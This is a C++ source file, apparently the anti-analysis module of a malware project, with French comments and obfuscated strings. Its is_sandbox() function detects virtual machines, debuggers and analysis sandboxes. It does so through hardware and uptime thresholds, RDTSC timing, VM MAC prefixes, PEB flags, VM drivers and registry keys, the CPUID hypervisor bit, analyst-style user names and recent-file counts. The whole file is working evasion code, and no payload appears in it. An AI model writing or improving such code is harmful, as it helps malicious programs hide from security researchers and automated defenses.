#include "sandbox.hpp"
#include "xstr.hpp"
#include <windows.h>
#include <shlobj.h>
#include <tlhelp32.h>
#include <filesystem>
#include <intrin.h>
#include <string>

namespace fs = std::filesystem;

static bool check_rdtsc_timing() {
    ULONGLONG t1 = __rdtsc();
    Sleep(1);
    ULONGLONG t2 = __rdtsc();
    return (t2 - t1) < 100000ULL;
}

static bool check_disk_total() {
    ULARGE_INTEGER total{};
    GetDiskFreeSpaceExA(XS("C:\\").c_str(), nullptr, &total, nullptr);
    return total.QuadPart < (60ULL * 1024 * 1024 * 1024);
}

static bool check_process_count() {
    HANDLE snap = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (snap == INVALID_HANDLE_VALUE) return false;
    PROCESSENTRY32 pe; pe.dwSize = sizeof(pe);
    int count = 0;
    if (Process32First(snap, &pe)) do { count++; } while (Process32Next(snap, &pe));
    CloseHandle(snap);
    return count < 25;
}

static bool check_mac_vendor() {
    // Adresses MAC de VM connues (3 premiers octets)
    const BYTE vm_macs[][3] = {
        {0x00,0x0C,0x29}, // VMware
        {0x00,0x50,0x56}, // VMware
        {0x08,0x00,0x27}, // VirtualBox
        {0x00,0x1C,0x42}, // Parallels
        {0x00,0x16,0x3E}, // Xen
    };
    IP_ADAPTER_INFO buf[8]; DWORD sz = sizeof(buf);
    if (GetAdaptersInfo(buf, &sz) != NO_ERROR) return false;
    for (auto& vm : vm_macs)
        if (memcmp(buf[0].Address, vm, 3) == 0) return true;
    return false;
}

static bool check_debugger_timing() {
    // IsDebuggerPresent standard
    if (IsDebuggerPresent()) return true;
    // NtGlobalFlag check (0x70 si debuggué)
    auto* peb = reinterpret_cast<BYTE*>(__readgsqword(0x60));
    return *(DWORD*)(peb + 0xBC) == 0x70;
}

bool is_sandbox() {
    SYSTEM_INFO si{}; GetSystemInfo(&si);
    if (si.dwNumberOfProcessors < 2) return true;

    MEMORYSTATUSEX ms{}; ms.dwLength = sizeof(ms);
    GlobalMemoryStatusEx(&ms);
    if (ms.ullTotalPhys < 2ULL * 1024 * 1024 * 1024) return true;

    if (GetTickCount64() < 5ULL * 60 * 1000) return true;

    ULARGE_INTEGER free_b{};
    GetDiskFreeSpaceExA(XS("C:\\").c_str(), nullptr, nullptr, &free_b);
    if (free_b.QuadPart < 50ULL * 1024 * 1024 * 1024) return true;

    if (check_disk_total())     return true;
    if (check_rdtsc_timing())   return true;
    if (check_process_count())  return true;
    if (check_mac_vendor())     return true;
    if (check_debugger_timing()) return true;

    const char* vm_files[] = {
        "C:\\windows\\System32\\drivers\\vmmouse.sys",
        "C:\\windows\\System32\\drivers\\vmhgfs.sys",
        "C:\\windows\\System32\\drivers\\vboxguest.sys",
        "C:\\windows\\System32\\drivers\\vboxmouse.sys",
        "C:\\windows\\System32\\drivers\\VBoxWddm.sys",
        "C:\\windows\\System32\\drivers\\vboxsf.sys",
        "C:\\windows\\System32\\drivers\\vboxdrv.sys",
        "C:\\program files\\vmware\\vmware tools\\vmtoolsd.exe",
        nullptr
    };
    for (int i = 0; vm_files[i]; i++)
        if (fs::exists(vm_files[i])) return true;

    int cpuid_res[4] = {};
    __cpuid(cpuid_res, 1);
    if (cpuid_res[2] & (1 << 31)) return true;

    const char* vm_keys[] = {
        "SOFTWARE\\VMware, Inc.\\VMware Tools",
        "SOFTWARE\\Oracle\\VirtualBox Guest Additions",
        "SYSTEM\\ControlSet001\\Services\\VBoxGuest",
        nullptr
    };
    for (int i = 0; vm_keys[i]; i++) {
        HKEY hk;
        if (RegOpenKeyExA(HKEY_LOCAL_MACHINE, vm_keys[i],
                          0, KEY_READ, &hk) == ERROR_SUCCESS) {
            RegCloseKey(hk); return true;
        }
    }

    char user[256] = {}, host[256] = {};
    DWORD sz = sizeof(user); GetUserNameA(user, &sz);
    sz = sizeof(host);       GetComputerNameA(host, &sz);
    std::string u = user, h = host;
    for (auto& c : u) c = tolower(c);
    for (auto& c : h) c = tolower(c);
    const char* bad[] = {
        "sandbox","malware","virus","sample","test",
        "cuckoo","analysis","wilbert","john","user",
        "admin","vmware","vbox","virtual", nullptr
    };
    for (int i = 0; bad[i]; i++)
        if (u.find(bad[i]) != std::string::npos ||
            h.find(bad[i]) != std::string::npos) return true;

    int recent_count = 0;
    char appdata[MAX_PATH];
    SHGetFolderPathA(nullptr, CSIDL_APPDATA, nullptr, 0, appdata);
    fs::path recent = fs::path(appdata).parent_path()
                    / XS("Roaming\\Microsoft\\Windows\\Recent");
    if (fs::exists(recent))
        for (auto& e : fs::directory_iterator(recent)) { (void)e; recent_count++; }
    if (recent_count < 10) return true;

    if (GetSystemMetrics(SM_CXSCREEN) < 800 ||
        GetSystemMetrics(SM_CYSCREEN) < 600) return true;

    return false;
}